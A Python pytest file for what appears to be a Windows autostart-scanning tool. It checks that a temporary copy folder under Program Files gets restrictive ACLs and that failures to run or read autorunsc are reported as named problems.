@pytest.mark.skipif(os.name != "nt" or not is_admin(), reason="needs administrator rights")
def test_only_administrators_can_write_beside_the_copy():
    with autoruns._admin_folder() as folder:
        (Path(folder) / "a.exe").write_bytes(b"x")
        assert Path(folder).parent == Path(os.environ["ProgramFiles"])
        for path in (folder, str(Path(folder) / "a.exe")):
            sddl = powershell.run("(Get-Acl -LiteralPath $data).Sddl", path).decode().strip()
            rights = {who: what for what, who in re.findall(r"\(A;[^;]*;(\w+);;;(\w+)\)", sddl)}
            assert rights == {"SY": "FA", "BA": "FA", "OW": "FR"}, sddl
            assert path != folder or sddl.startswith("O:BA"), sddl
    assert not Path(folder).exists()


def test_a_refused_autorunsc_is_not_said_to_cost_the_built_in_check(tool, tmp_path, monkeypatch):
    monkeypatch.setattr(service, "COLLECTORS", [autoruns.AutorunsCollector()])
    ctx = ScanContext(root=tmp_path, now=0.0)
    service.collect_all(ctx, log=lambda *a: None)
    assert ctx.problems[0].startswith("the fuller autostart list: ")


def test_an_autorunsc_that_cannot_be_read_is_named(tool, tmp_path, monkeypatch):
    # the Store's app aliases: Windows can start them, but no program can read them
    def denied(*a, **k):
        raise OSError(22, "Invalid argument")
    monkeypatch.setattr(autoruns, "microsofts_own", lambda p: False)
    monkeypatch.setattr(autoruns, "open", denied, raising=False)
    monkeypatch.setattr(native, "gather", lambda problems: {})
    _, named = _collect(monkeypatch, tmp_path)
    assert len(named) == 1 and "Invalid argument" in named[0]
